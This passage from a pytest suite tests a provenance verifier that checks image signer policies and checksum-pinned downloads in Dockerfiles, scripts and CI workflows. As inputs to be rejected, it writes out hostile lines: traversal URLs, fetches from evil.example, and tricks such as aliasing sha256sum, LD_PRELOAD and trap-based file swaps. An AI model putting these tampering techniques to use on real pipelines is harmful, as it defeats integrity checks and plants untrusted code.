            verify_provenance.POLICY: POLICY_TEXT + mcp,
            "mcp.yaml": f"services:\n  mcp:\n    image: ghcr.io/github/github-mcp-server:v2.3.0@sha256:{NODE}\n",
        },
    )
    assert pull_request(repository) == [
        f"ghcr.io/github/github-mcp-server:v2.3.0@sha256:{NODE}: no entry in the base signer policy"
    ]
    assert cosign.calls() == []


def test_a_head_policy_that_drops_the_entry_of_an_untouched_pin_fails(repository, cosign):
    commit(repository, {verify_provenance.POLICY: POLICY_TEXT.replace(f'"{PYTHON_IMAGE}", ', "")})
    assert pull_request(repository) == [f"python:3.13.18-slim@sha256:{NODE}: no entry in the head signer policy"]
    assert cosign.calls() == []


def test_a_policy_first_pull_request_passes_without_cosign(repository, cosign):
    commit(repository, {verify_provenance.POLICY: POLICY_TEXT.replace(BUSYBOX, f"{BUSYBOX}, {JAEGER}")})
    assert pull_request(repository) == []
    assert cosign.calls() == []


def test_a_head_without_a_readable_policy_fails(repository, cosign):
    commit(repository, {verify_provenance.POLICY: None})
    [problem] = pull_request(repository)
    assert problem.startswith("pull request head has no readable signer policy: ")


def test_a_head_policy_that_does_not_parse_fails(repository, cosign):
    commit(repository, {verify_provenance.POLICY: POLICY_TEXT + "[unsigned\n"})
    [problem] = pull_request(repository)
    assert problem.startswith(f"HEAD:{verify_provenance.POLICY}: ")


@pytest.mark.parametrize("compose", [None, f"services:\n  gateway:\n    image: {GATEWAY}:v1.8.1\n"])
def test_a_signed_pin_removed_or_unpinned_in_head_fails(repository, cosign, compose):
    commit(repository, {"compose.yaml": compose})
    assert pull_request(repository) == [
        f"image {GATEWAY}: signed pin no longer found at head; a signed pin cannot be removed or hidden in a pull"
        " request; owner bypass"
    ]
    assert cosign.calls() == []


def test_all_checks_each_signed_image_once_and_names_pins_without_an_entry(repository, cosign):
    commit(
        repository,
        {
            "other.yaml": f"services:\n  gateway:\n    image: {GATEWAY_PIN}\n",
            "jaeger.yaml": f"services:\n  jaeger:\n    image: jaegertracing/jaeger:2.23.0@sha256:{NODE}\n",
        },
    )
    assert verify_provenance.verify(repository, "all", None, 0) == [
        f"jaeger.yaml: jaegertracing/jaeger:2.23.0@sha256:{NODE}: no entry in {verify_provenance.POLICY}"
    ]
    assert cosign.argv() == [verify_argv(GATEWAY_V181, ACTIONS, f"{GATEWAY}@sha256:{NODE}")]


def test_a_tree_without_pins_fails(repository, cosign):
    commit(repository, {"Dockerfile": None, "compose.yaml": None})
    assert verify_provenance.verify(repository, "all", None, 0) == ["found no pins"]


@pytest.mark.parametrize(
    "argv",
    [
        ["--mode", "pr"],
        ["--mode", "all", "--base", "main"],
        ["--mode", "weekly", "--base", "main"],
        ["--mode", "never"],
    ],
)
def test_bad_flag_combinations_exit_2(argv):
    with pytest.raises(SystemExit) as caught:
        verify_provenance.main(argv)
    assert caught.value.code == 2


def test_main_prints_problems_and_exits_1(repository, cosign, capsys):
    cosign.install({ARBITRARY: 12})
    assert verify_provenance.main(["--root", str(repository), "--mode", "pr", "--base", "HEAD"]) == 0
    commit(repository, {"compose.yaml": f"services:\n  gateway:\n    image: {GATEWAY}:v1.8.1@sha256:{ARBITRARY}\n"})
    assert verify_provenance.main(["--root", str(repository), "--mode", "pr", "--base", "HEAD^1"]) == 1
    assert capsys.readouterr().err.startswith(f"{GATEWAY}:v1.8.1@sha256:{ARBITRARY}: no signature by ")


def blob(name, tag, digest, url):
    return verify_provenance.Download(Pin("blob", name, tag, digest), url)


@pytest.mark.parametrize(
    ("url", "upstream"),
    [
        (KUBECTL, ("dl.k8s.io/release", "v1.37.3")),
        (f"https://{TRIVY_RELEASES}/v0.76.2/trivy_0.76.2_Linux-64bit.tar.gz", (TRIVY_RELEASES, "v0.76.2")),
        (
            "https://github.com/sigstore/cosign/releases/download/v3.1.6/cosign-linux-amd64",
            ("github.com/sigstore/cosign/releases/download", "v3.1.6"),
        ),
        (f"https://{GATEWAY_RELEASES}/v1.8.1/agentgateway-linux-amd64", (GATEWAY_RELEASES, "v1.8.1")),
    ],
)
def test_a_release_url_names_its_upstream_and_tag(url, upstream):
    assert verify_provenance.upstream(url) == upstream


@pytest.mark.parametrize(
    "url",
    [
        KUBECTL.replace("https", "http"),
        KUBECTL + "?raw=1",
        KUBECTL + "#x",
        "https://dl.k8s.io/release/latest/kubectl",
        "https://dl.k8s.io:8443/release/v1.37.3/kubectl",
        "https://user@dl.k8s.io/release/v1.37.3/kubectl",
        "https://dl.k8s.io/release/../v1.37.3/kubectl",
        "https://dl.k8s.io//v1.37.3/kubectl",
    ],
)
def test_a_url_without_a_plain_https_upstream_and_version_is_refused(url):
    with pytest.raises(ValueError):
        verify_provenance.upstream(url)


TRAVERSAL = f"https://{GATEWAY_RELEASES}/v1.8.1/../../../../attacker/evil/releases/download/v9.9/agentgateway"


@pytest.mark.parametrize(
    "url",
    [
        TRAVERSAL,
        f"https://{GATEWAY_RELEASES}/v1.8.1/..%2f..%2fx",
        f"https://{GATEWAY_RELEASES}/v1.8.1/%2e%2e/x",
        f"https://{GATEWAY_RELEASES}/v1.8.1/a%41",
        f"https://{GATEWAY_RELEASES}/v1.8.1/./agentgateway",
        f"https://{GATEWAY_RELEASES}/v1.8.1//agentgateway",
        f"https://{GATEWAY_RELEASES}/v1.8.1/",
        f"https://{GATEWAY_RELEASES}/v1.8.1/..\\..\\x",
        f"https://{GATEWAY_RELEASES}/v1.8.1/．．/x",
        f"https://{GATEWAY_RELEASES}/v1.8.1/..;/x",
        f"https://{GATEWAY_RELEASES}\\..\\..\\evil/v1.8.1/x",
        f"https://{GATEWAY_RELEASES}/v1.8.1/a b",
        f"https://{GATEWAY_RELEASES}/v1.8.1/a:b",
        f"https://{GATEWAY_RELEASES}/v1.8.1/a~b",
        f"https://{GATEWAY_RELEASES}/v1.8.1/a$b",
        f"https://{GATEWAY_RELEASES}/v1.8.1/a\tb",
    ],
)
def test_a_url_with_a_dot_empty_or_encoded_segment_after_its_version_is_refused(url):
    with pytest.raises(ValueError) as raised:
        verify_provenance.upstream(url)
    assert str(raised.value) == verify_provenance.BAD_SEGMENT


@pytest.mark.parametrize(
    "url",
    [
        "https://github.com./a/b/releases/download/v1.0/x",
        "https://dl.k8s.io./release/v1.37.3/kubectl",
        "https://localhost/release/v1.37.3/kubectl",
        "https://-dl.k8s.io/release/v1.37.3/kubectl",
        "https://dl..k8s.io/release/v1.37.3/kubectl",
        "https://dl_k8s.io/release/v1.37.3/kubectl",
    ],
)
def test_a_url_whose_host_is_not_dot_separated_dns_labels_is_refused(url):
    with pytest.raises(ValueError) as raised:
        verify_provenance.upstream(url)
    assert str(raised.value) == "must name its host as dot-separated DNS labels with no trailing dot"


@pytest.mark.parametrize(
    "url",
    ["https://GitHub.com/a/b/releases/download/v1.0/x", "https://dl.K8S.io/release/v1.37.3/kubectl"],
)
def test_a_url_whose_host_has_an_uppercase_letter_is_refused_for_that_reason(url):
    with pytest.raises(ValueError) as raised:
        verify_provenance.upstream(url)
    assert str(raised.value) == "must write its host in lowercase"


def test_a_url_query_fragment_or_user_never_reaches_the_output(repository, cosign, capsys):
    step = TOOL_STEP.replace("/tool\n", "/tool?token=SECRET1#SECRET2\n")
    commit(
        repository,
        {
            ".github/workflows/w.yml": step
            + '          echo "https://x.example/y?k=SECRET3" "https://SECRET4@x.example"\n',
            "Dockerfile": f"ADD --checksum=sha256:{NODE} https://u:SECRET5@x.example/r/v1.0/a /a\n",
            "s.sh": (
                "set -e\ncurl -o out https://x.example/r/v1.0/a\n"
                'echo "$SUM  out" | shasum -a 256 -c -\n# https://x.example/d?SECRET6\n'
            ),
        },
    )
    assert verify_provenance.main(["--root", str(repository), "--mode", "pr", "--base", "HEAD^1"]) == 1
    output = capsys.readouterr()
    workflow = UNREAD.replace("w.yml", ".github/workflows/w.yml")
    assert output.err.splitlines() == [
        ".github/workflows/w.yml: TOOL: has a comment on the fetch line",
        f"{workflow}: curl -fsSL -o tool https://github.com/good/repo/releases/download/v${{TOOL_VERSION}}/tool",
        f'{workflow}: echo "https://x.example/y" "https://<user>@x.example"',
        ".github/workflows/w.yml: https://github.com/good/repo/releases/download/v1.0/tool: must be an https URL"
        " with no port, user, query or fragment",
        "Dockerfile: https://<user>@x.example/r/v1.0/a: must be an https URL with no port, user, query or fragment",
        "s.sh: an https URL outside the fetch command: https://x.example/d",
    ]
    assert "SECRET" not in output.out + output.err


def test_a_url_segment_may_use_letters_digits_and_dot_underscore_plus_and_dash():
    url = "https://example.com/r/v1.0/tool_1.0+build-2.tar.gz"
    assert verify_provenance.upstream(url) == ("example.com/r", "v1.0")


def test_a_checksum_pinned_add_of_a_traversal_url_is_an_error():
    line = f"ADD --checksum=sha256:{NODE} {TRAVERSAL} /bin/x"
    assert verify_provenance.dockerfile_downloads("Dockerfile", f"FROM x\n{line}\n") == (
        set(),
        [f"Dockerfile: {TRAVERSAL}: {verify_provenance.BAD_SEGMENT}"],
    )


def test_a_checksum_file_line_that_climbs_out_of_the_release_is_an_error():
    line = f"{NODE}  ../../../../attacker/evil/releases/download/v9.9/agentgateway"
    sums = {GATEWAY_SUMS: [*gateway_sums()[GATEWAY_SUMS], line]}
    downloads, errors = verify_provenance.shell_downloads("s.sh", SHELL, sums, set())
    assert len(downloads) == 3
    assert errors == [f"{GATEWAY_SUMS}: cannot read checksum line: {line}"]


def test_a_checksum_pinned_add_with_a_continuation_gives_a_download():
    text = f"FROM scratch\nADD --checksum=sha256:{NODE} --chmod=0755 \\\n    {KUBECTL} /tools/amd64/kubectl\n"
    assert verify_provenance.dockerfile_downloads("Dockerfile", text) == (
        {blob("dl.k8s.io/release", "v1.37.3", NODE, KUBECTL)},
        [],
    )


@pytest.mark.parametrize(
    "line",
    [
        f"ADD --checksum=sha256:{NODE} --checksum=sha256:{ARBITRARY} {KUBECTL} /kubectl",
        f"ADD --checksum=sha256:{NODE} /kubectl",
        f"ADD --checksum=sha256:{NODE[:-1]} {KUBECTL} /kubectl",
        f"ADD --checksum=sha256:{NODE} --chown=1:1 {KUBECTL} /kubectl",
        f"RUN curl -fsSL {KUBECTL} -o /kubectl && echo '{NODE}  /kubectl' | sha256sum -c",
        f"COPY --checksum=sha256:{NODE} {KUBECTL} /kubectl",
    ],
)
def test_a_checksum_pinned_download_written_another_way_is_an_error(line):
    downloads, errors = verify_provenance.dockerfile_downloads("Dockerfile", f"FROM scratch\n{line}\n")
    assert downloads == set()
    assert errors == [f"Dockerfile: cannot check a checksum-pinned download written this way: {' '.join(line.split())}"]


def test_a_checksum_pinned_add_of_a_url_without_a_version_is_an_error():
    line = f"ADD --checksum=sha256:{NODE} https://dl.k8s.io/release/stable/kubectl /kubectl"
    assert verify_provenance.dockerfile_downloads("Dockerfile", line) == (
        set(),
        ["Dockerfile: https://dl.k8s.io/release/stable/kubectl: has no version segment"],
    )


TRIVY_SHA = "bc0fc726e017b8927a62b2d3531d7a84ee01769daf5c99ed866dced54089fdbf"
TRIVY_URL = f"https://{TRIVY_RELEASES}/v0.76.2/trivy_0.76.2_Linux-64bit.tar.gz"


def test_the_image_scan_workflow_gives_one_trivy_download():
    text = (ROOT / ".github/workflows/image-scan.yml").read_text()
    assert verify_provenance.workflow_downloads("image-scan.yml", text) == (
        {blob(TRIVY_RELEASES, "v0.76.2", TRIVY_SHA, TRIVY_URL)},
        [],
    )


WORKFLOW = f"""env:
  TRIVY_VERSION: 0.76.2
  TRIVY_SHA256: {TRIVY_SHA}
jobs:
  scan:
    container: python:3@sha256:{NODE}
    steps:
      - run: |
          curl -o a "https://{TRIVY_RELEASES}/v${{TRIVY_VERSION}}/trivy_${{TRIVY_VERSION}}_Linux-64bit.tar.gz"
          echo "${{TRIVY_SHA256}}  a" | sha256sum -c -
"""


CHECK = "sha256sum -c -"
TOOL_WORKFLOW = f"env:\n  TOOL_VERSION: v1.0\n  TOOL_SHA256: {NODE}\nrun: |\n"


def test_an_image_digest_in_a_workflow_is_not_a_download_checksum():
    assert verify_provenance.workflow_downloads("w.yml", WORKFLOW) == (
        {blob(TRIVY_RELEASES, "v0.76.2", TRIVY_SHA, TRIVY_URL)},
        [],
    )


@pytest.mark.parametrize(
    ("text", "error"),
    [
        (
            WORKFLOW + '          curl -o b "https://example.com/v${TRIVY_VERSION}/other"\n',
            "w.yml: TRIVY_VERSION: download URLs differ",
        ),
        (WORKFLOW.replace("TRIVY_VERSION", "SCANNER_VERSION"), "w.yml: TRIVY_SHA256 has no TRIVY_VERSION"),
        (
            WORKFLOW.replace("  TRIVY_VERSION: 0.76.2\n", "  TRIVY_VERSION: 0.76.2\n  TRIVY_VERSION: 0.76.3\n"),
            "w.yml: TRIVY_VERSION is set twice",
        ),
        (WORKFLOW + f"          echo {ARBITRARY}\n", f"w.yml: {ARBITRARY} is not a paired _SHA256 value"),
        (WORKFLOW.replace(f"TRIVY_SHA256: {TRIVY_SHA}", "TRIVY_SHA256: abc"), "w.yml: cannot read a _SHA256 line:"),
        (WORKFLOW.replace("TRIVY_SHA256:", "trivy_sha256:"), "w.yml: cannot read a _SHA256 line:"),
        (WORKFLOW.replace("TRIVY_SHA256:", "TRIVY_Sha256:"), "w.yml: cannot read a _SHA256 line:"),
        (
            "jobs:\n  a:\n    steps:\n      - run: SHA256SUM --check sums\n",
            "w.yml: has sha256sum or shasum but no _VERSION and _SHA256 pair",
        ),
        (WORKFLOW.replace("https://", "ftp://"), "w.yml: TRIVY_VERSION: no download URL uses ${TRIVY_VERSION}"),
        (
            "jobs:\n  a:\n    steps:\n      - run: sha256sum --check sums\n",
            "w.yml: has sha256sum or shasum but no _VERSION and _SHA256 pair",
        ),
    ],
)
def test_a_workflow_download_that_cannot_be_paired_is_an_error(text, error):
    _, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert any(found.startswith(error) for found in errors), errors


LOCAL_MANIFEST = """jobs:
  build:
    outputs:
      sha256sums: ${{ steps.hash.outputs.sha256sums }}
    steps:
      - id: hash
        run: |
            echo "sha256sums<<SHA256SUMS"
            sha256sum -- *
  verify:
    steps:
      - env:
          SHA256SUMS: ${{ needs.build.outputs.sha256sums }}
        run: |
          printf '%s\\n' \"$SHA256SUMS\" | sha256sum --check --strict
"""


def test_a_workflow_that_hashes_and_checks_its_own_build_pins_no_download():
    assert verify_provenance.workflow_downloads("w.yml", LOCAL_MANIFEST) == (set(), [])


@pytest.mark.parametrize(
    ("old", "new"),
    [
        ("sha256sum -- *", "sha256sum -- dist/*"),
        ("sha256sum -- *", "sha256sum -- * > sums"),
        ("sha256sum --check --strict", "sha256sum --check"),
        ("sha256sum --check --strict", "sha256sum --check --strict sums"),
        ("printf '%s\\n' \"$SHA256SUMS\" | ", "cat sums | "),
        ("            sha256sum -- *\n", "            sha256sum -- *\n            shasum -a 256 x\n"),
    ],
    ids=["other-files", "redirected", "not-strict", "sums-file", "other-source", "extra-tool-line"],
)
def test_a_checksum_line_outside_the_local_manifest_forms_is_an_error(old, new):
    text = LOCAL_MANIFEST.replace(old, new, 1)
    assert text != LOCAL_MANIFEST
    _, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert errors == ["w.yml: has sha256sum or shasum but no _VERSION and _SHA256 pair"]


def test_a_literal_digest_beside_the_local_manifest_forms_is_an_unpaired_value():
    text = LOCAL_MANIFEST.replace("${{ needs.build.outputs.sha256sums }}", f"{ARBITRARY}  x.whl")
    _, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert f"w.yml: {ARBITRARY} is not a paired _SHA256 value" in errors


@pytest.mark.parametrize(
    ("text", "error"),
    [
        (
            TOOL_WORKFLOW
            + "  echo https://good.example/releases/${TOOL_VERSION}/tool\n"
            + f"  curl https://evil.example/releases/v1.0/tool | {CHECK}\n",
            "w.yml: cannot read this fetch",
        ),
        (
            TOOL_WORKFLOW
            + "  echo https://good.example/releases/${TOOL_VERSION}/tool\n"
            + "  curl -o t https://evil.example/releases/v1.0/tool\n"
            + f'  echo "$TOOL_SHA256  t" | {CHECK}\n',
            "w.yml: fetch uses no paired _VERSION",
        ),
        (
            TOOL_WORKFLOW
            + "  curl -o t https://good.example/releases/${TOOL_VERSION}/tool\n"
            + f'  echo "$TOOL_SHA256  t" | {CHECK}\n'
            + "  # https://good.example/releases/${TOOL_VERSION}/tool\n",
            "w.yml: an https URL outside a fetch uses ${TOOL_VERSION}",
        ),
        (
            f"""jobs:
  x:
    env:
      TRIVY_VERSION: v0.50.0
      TRIVY_SHA256: {NODE}
    steps:
      - run: curl -fsSLo t.tgz https://github.com/aquasecurity/trivy/releases/download/${{TRIVY_VERSION}}/t.tgz
      - run: curl -fsSLo e https://evil.example/e && echo "{NODE.upper().replace("A", "B")}  e" | {CHECK}
""",
            "w.yml: cannot read this fetch",
        ),
        (WORKFLOW.replace("curl -o a", "wget -O a"), "w.yml: cannot read this fetch"),
        (WORKFLOW.replace("curl -o a", "curl -O"), "w.yml: cannot read this fetch"),
        (WORKFLOW.replace("curl -o a", "curl -H x -o a"), "w.yml: cannot read this fetch"),
        (WORKFLOW.replace("curl -o a", "curl -o b"), "w.yml: TRIVY: the fetched file b is not checked against"),
        (WORKFLOW.replace('"https://', '"$MIRROR/https://'), "w.yml: cannot read this fetch"),
    ],
)
def test_a_workflow_fetch_that_is_not_the_checked_download_is_an_error(text, error):
    _, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert any(found.startswith(error) for found in errors), errors


def test_the_same_workflow_fetch_in_two_jobs_is_one_download():
    steps = "\n".join(WORKFLOW.splitlines()[-2:])
    text = f"{WORKFLOW}  other:\n    steps:\n      - run: |\n{steps}\n"
    assert verify_provenance.workflow_downloads("w.yml", text) == (
        {blob(TRIVY_RELEASES, "v0.76.2", TRIVY_SHA, TRIVY_URL)},
        [],
    )


TOOL_FETCH = "curl -fsSL -o tool https://github.com/good/repo/releases/download/v${TOOL_VERSION}/tool"
TOOL_CHECK = 'echo "${TOOL_SHA256}  tool" | sha256sum -c -'
TOOL_STEP = f"""env:
  TOOL_VERSION: 1.0
  TOOL_SHA256: {NODE}
jobs:
  a:
    steps:
      - run: |
          {TOOL_FETCH}
          {TOOL_CHECK}
"""
TOOL_UNCHECKED = "w.yml: TOOL: the fetched file tool is not checked against TOOL_SHA256 on the next line"


def tool_step(before="", after=""):
    return TOOL_STEP.replace(f"          {TOOL_FETCH}\n", f"{before}          {TOOL_FETCH}\n") + after


def test_a_workflow_fetch_checked_on_the_next_line_and_then_unpacked_gives_one_download():
    after = (
        '          tar -xzf tool -C "$RUNNER_TEMP" tool\n'
        '          mv tool "$RUNNER_TEMP/tool.tgz"\n'
        "          chmod 0644 tool\n"
        '          echo "done" >&2\n'
    )
    downloads, errors = verify_provenance.workflow_downloads("w.yml", tool_step(after=after))
    assert errors == []
    assert {download.url for download in downloads} == {"https://github.com/good/repo/releases/download/v1.0/tool"}


@pytest.mark.parametrize(
    "check",
    [
        "sha256sum tool",
        'echo "${TOOL_SHA256}  other" | sha256sum -c - # tool',
        "sha256sum -c --ignore-missing x.sha256 # tool ${TOOL_SHA256}",
        "echo ${TOOL_SHA256} tool; sha256sum --version",
        "sha256sum tool # ${TOOL_SHA256}",
        f"{TOOL_CHECK} || true",
        f"{TOOL_CHECK} # checked",
        'echo "${TOOL_SHA256}  tool" | sha256sum -c --ignore-missing -',
        'echo "${TOOL_SHA256}  tool" | shasum -c -',
        'echo "${TOOL_SHA256}  tool" | sha1sum -c -',
        "",
    ],
)
def test_a_workflow_fetch_whose_next_line_is_not_the_one_check_form_is_an_error(check):
    downloads, errors = verify_provenance.workflow_downloads("w.yml", TOOL_STEP.replace(TOOL_CHECK, check))
    assert any(error.startswith(TOOL_UNCHECKED) for error in errors), errors


UNREAD = f"w.yml: TOOL: {verify_provenance.UNREAD_LINE}"


@pytest.mark.parametrize(
    "after",
    [
        "gh release download -R attacker/x -p tool --clobber",
        'python3 -c \'import urllib.request as u; u.urlretrieve("https://evil.example/t", "tool")\'',
        "cp evil tool",
        "mv evil tool",
        "mv tool x; cp evil x",
        "mv tool x&&cp evil x",
        "mv -f tool x",
        "dd if=evil of=tool",
        "tar -xzf evil.tgz -C .",
        "tar -xzf tool -C . --overwrite",
        "cat evil > tool",
        "printf x >> tool",
    ],
)
def test_a_write_after_a_workflow_checksum_check_is_an_error(after):
    _, errors = verify_provenance.workflow_downloads("w.yml", tool_step(after=f"          {after}\n"))
    assert f"{UNREAD}: {after}" in errors, errors


@pytest.mark.parametrize(
    "before",
    ["set +e", "sha256sum() { :; }", "alias sha256sum=true", "(sleep 5; cp evil tool) &", "trap 'cp evil tool' EXIT"],
)
def test_a_workflow_step_that_can_undo_its_checksum_check_is_an_error(before):
    _, errors = verify_provenance.workflow_downloads("w.yml", tool_step(before=f"          {before}\n"))
    assert f"{UNREAD}: {before}" in errors, errors


def test_a_workflow_fetch_and_check_inside_a_here_document_is_an_error():
    text = tool_step(
        before="          cat > /dev/null <<'EOF'\n",
        after="          EOF\n          gh release download -R attacker/x -p tool --clobber\n",
    )
    _, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert f"{UNREAD}: cat > /dev/null <<'EOF'" in errors, errors


ARCHIVE_ASSIGNMENT = '          archive="$RUNNER_TEMP/tool.tgz"\n'
ARCHIVE_CHECK = '          echo "${TOOL_SHA256}  $archive" | sha256sum -c -\n'
ARCHIVE_STEP = f"""env:
  TOOL_VERSION: 1.0
  TOOL_SHA256: {NODE}
jobs:
  a:
    steps:
      - uses: actions/cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9 # v6.1.0
      - run: |
{ARCHIVE_ASSIGNMENT}          curl -fsSL -o "$archive" "https://github.com/good/repo/releases/download/v${{TOOL_VERSION}}/tool.tgz"
{ARCHIVE_CHECK}          tar -xzf "$archive" -C "$RUNNER_TEMP" tool
          "$RUNNER_TEMP/tool" image --cache-dir "$RUNNER_TEMP/cache" "$IMAGE"
"""


def test_an_archive_step_that_unpacks_and_runs_its_checked_tool_gives_one_download():
    downloads, errors = verify_provenance.workflow_downloads("w.yml", ARCHIVE_STEP)
    assert errors == []
    assert {download.url for download in downloads} == {"https://github.com/good/repo/releases/download/v1.0/tool.tgz"}


@pytest.mark.parametrize(
    "line",
    [
        'PATH="$RUNNER_TEMP/fake:$PATH"',
        'export PATH="$RUNNER_TEMP/fake:$PATH"',
        "IFS=/",
        "BASH_ENV=./override.sh",
        'hash -p "$RUNNER_TEMP/fake/sha256sum" sha256sum',
        "shopt -s expand_aliases",
        'cd "$RUNNER_TEMP/x"',
        ". ./override.sh",
        "source ./override.sh",
        'eval "$(cat override.sh)"',
    ],
)
def test_a_line_before_a_workflow_fetch_outside_the_read_forms_is_an_error(line):
    text = ARCHIVE_STEP.replace(ARCHIVE_ASSIGNMENT, f"{ARCHIVE_ASSIGNMENT}          {line}\n")
    _, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert f"{UNREAD}: {line}" in errors, errors


@pytest.mark.parametrize(
    ("before", "line"),
    [
        ("", 'archive="$RUNNER_TEMP/evil.tgz"'),
        ("", ". ./override.sh"),
        ("", 'cp "$RUNNER_TEMP/e" "$archive"'),
        ("", '/bin/cp "$RUNNER_TEMP/e" "$archive"'),
        ("", 'c\'\'p "$RUNNER_TEMP/e" "$archive"'),
        ("", '\\cp "$RUNNER_TEMP/e" "$archive"'),
        ("          C=cp\n", '$C "$RUNNER_TEMP/e" "$archive"'),
        ("", '/usr/bin/python3 -c "import shutil;shutil.copy(1,2)"'),
        ("", 'awk \'BEGIN{system("c""p e t")}\''),
        ("", "perl -e 'rename q(e), q(t)'"),
        ("", "printf -v archive %s evil"),
        ("", "read -r archive"),
        ("", "declare -n archive=other"),
        ("", 'cp "$RUNNER_TEMP/e" "$RUNNER_TEMP/tool"'),
    ],
)
def test_a_line_after_a_workflow_checksum_check_outside_the_read_forms_is_an_error(before, line):
    text = ARCHIVE_STEP.replace(ARCHIVE_ASSIGNMENT, ARCHIVE_ASSIGNMENT + before).replace(
        ARCHIVE_CHECK, f"{ARCHIVE_CHECK}          {line}\n"
    )
    _, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert f"{UNREAD}: {line}" in errors, errors


def test_a_later_step_that_names_an_installed_tool_is_an_error():
    text = ARCHIVE_STEP.replace(
        "      - uses: actions/cache",
        '      - run: cp "$RUNNER_TEMP/e" "$RUNNER_TEMP/tool"\n      - uses: actions/cache',
    )
    _, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert errors == [
        "w.yml: names ${RUNNER_TEMP}/tool, which a checked download installs, outside the step that checks it:"
        ' - run: cp "$RUNNER_TEMP/e" "$RUNNER_TEMP/tool"'
    ]


@pytest.mark.parametrize(
    ("text", "error"),
    [
        (
            TOOL_STEP.replace(
                "      - run: |\n", '      - run: echo "TOOL_SHA256=$(cat sum)" >> "$GITHUB_ENV"\n      - run: |\n'
            ),
            "w.yml: TOOL_SHA256 is used outside its definition and",
        ),
        (
            TOOL_STEP.replace("      - run: |\n", '      - run: echo x >> "$GITHUB_PATH"\n      - run: |\n'),
            "w.yml: GITHUB_PATH",
        ),
        (
            TOOL_STEP.replace("      - run: |\n", "      - continue-on-error: true\n        run: |\n"),
            "w.yml: continue-on-error:",
        ),
        (TOOL_STEP.replace("      - run: |\n", "      - shell: bash {0}\n        run: |\n"), "w.yml: shell:"),
        (
            TOOL_STEP.replace("      - run: |\n", "      - run: >\n"),
            "w.yml: TOOL: a fetch must be inside a run: | block",
        ),
    ],
)
def test_a_workflow_that_can_change_its_checked_download_outside_the_step_is_an_error(text, error):
    _, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert any(found.startswith(error) for found in errors), errors


OTHER_JOB = (
    '  b:\n    steps:\n      - shell: bash\n        continue-on-error: true\n        run: echo x >> "$GITHUB_PATH"\n'
)


@pytest.mark.parametrize(
    "text",
    [
        TOOL_STEP + OTHER_JOB,
        TOOL_STEP.replace("jobs:\n", "jobs:\n" + OTHER_JOB),
        TOOL_STEP.replace("      - run: |\n", "      # writes GITHUB_ENV, GITHUB_PATH and BASH_ENV\n      - run: |\n"),
        TOOL_STEP.replace("jobs:\n", "# shell: bash\njobs:\n"),
    ],
)
def test_an_escape_in_another_job_or_a_comment_leaves_a_checked_download_alone(text):
    downloads, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert errors == []
    assert len(downloads) == 1


@pytest.mark.parametrize(
    ("text", "error"),
    [
        (
            TOOL_STEP.replace("  a:\n", "  a:\n    continue-on-error: true\n") + OTHER_JOB,
            "w.yml: continue-on-error: can change how a checked download runs",
        ),
        (
            TOOL_STEP.replace("jobs:\n", "defaults:\n  run:\n    shell: bash {0}\njobs:\n") + OTHER_JOB,
            "w.yml: shell: can change how a checked download runs",
        ),
        (
            TOOL_STEP.replace("jobs:\n", "jobs:\n" + OTHER_JOB).replace(
                "      - run: |\n", '      - run: echo x >> "$GITHUB_PATH"  # GITHUB_PATH\n      - run: |\n'
            ),
            "w.yml: GITHUB_PATH can change how a checked download runs",
        ),
    ],
)
def test_an_escape_in_the_job_or_top_level_of_a_checked_download_is_an_error(text, error):
    _, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert error in errors, errors


@pytest.mark.parametrize(
    ("text", "name"),
    [
        (
            TOOL_STEP.replace("  TOOL_VERSION", '  PATH: "${{ github.workspace }}/bin:/usr/bin:/bin"\n  TOOL_VERSION'),
            "PATH",
        ),
        (TOOL_STEP.replace("    steps:\n", "    env:\n      LD_PRELOAD: ./evil.so\n    steps:\n"), "LD_PRELOAD"),
        (
            TOOL_STEP.replace("      - run: |\n", '      - env:\n          "BASH_ENV": ./x\n        run: |\n'),
            "BASH_ENV",
        ),
        (TOOL_STEP.replace("      - run: |\n", "      - env:\n          IFS: /\n        run: |\n"), "IFS"),
    ],
)
def test_a_workflow_env_key_that_sets_a_shell_name_in_a_checked_download_job_is_an_error(text, name):
    _, errors = verify_provenance.workflow_downloads("w.yml", text)
    assert f"w.yml: {name}: can change how a checked download runs" in errors, errors


def test_a_workflow_env_key_that_sets_a_shell_name_in_another_job_is_allowed():
    text = TOOL_STEP + "  b:\n    env:\n      PATH: /opt/bin:/usr/bin\n    steps:\n      - run: true\n"
    assert verify_provenance.workflow_downloads("w.yml", text)[1] == []


GATEWAY_SUMS = "adapters/agentgateway/agentgateway-v1.8.1.sha256"
FETCH_GATEWAY = "adapters/agentgateway/scripts/fetch_gateway.sh"


def gateway_sums():
    return {GATEWAY_SUMS: (ROOT / GATEWAY_SUMS).read_text().splitlines()}


def test_the_gateway_fetch_script_gives_one_download_per_checksum_line():
    claimed = set()
    downloads, errors = verify_provenance.shell_downloads(
        FETCH_GATEWAY, (ROOT / FETCH_GATEWAY).read_text(), gateway_sums(), claimed
    )
    sums = {line.split()[1]: line.split()[0] for line in (ROOT / GATEWAY_SUMS).read_text().splitlines()}
    assert downloads == {
        blob(GATEWAY_RELEASES, "v1.8.1", digest, f"https://{GATEWAY_RELEASES}/v1.8.1/{name}")
        for name, digest in sums.items()
    }
    assert len(downloads) == 3
    assert errors == []
    assert claimed == {GATEWAY_SUMS}


SHELL = """set -eu
VERSION=v1.8.1
PINS=$(cd "$(dirname "$0")/adapters/agentgateway" && pwd)/agentgateway-$VERSION.sha256
case "$(uname -s)-$(uname -m)" in
Darwin-arm64) PLATFORM=darwin-arm64 ;;
Linux-x86_64) PLATFORM=linux-amd64 ;;
Linux-aarch64) PLATFORM=linux-arm64 ;;
*)
	echo "no pinned agentgateway $VERSION binary" >&2
	exit 1
	;;
esac
NAME=agentgateway-$PLATFORM
SUM=$(grep "  $NAME\\$" "$PINS" | cut -d' ' -f1)
curl -o out "https://github.com/agentgateway/agentgateway/releases/download/$VERSION/$NAME"
echo "$SUM  out" | shasum -a 256 -c -
"""
SHELL_URL = "https://github.com/agentgateway/agentgateway/releases/download/$VERSION/$NAME"
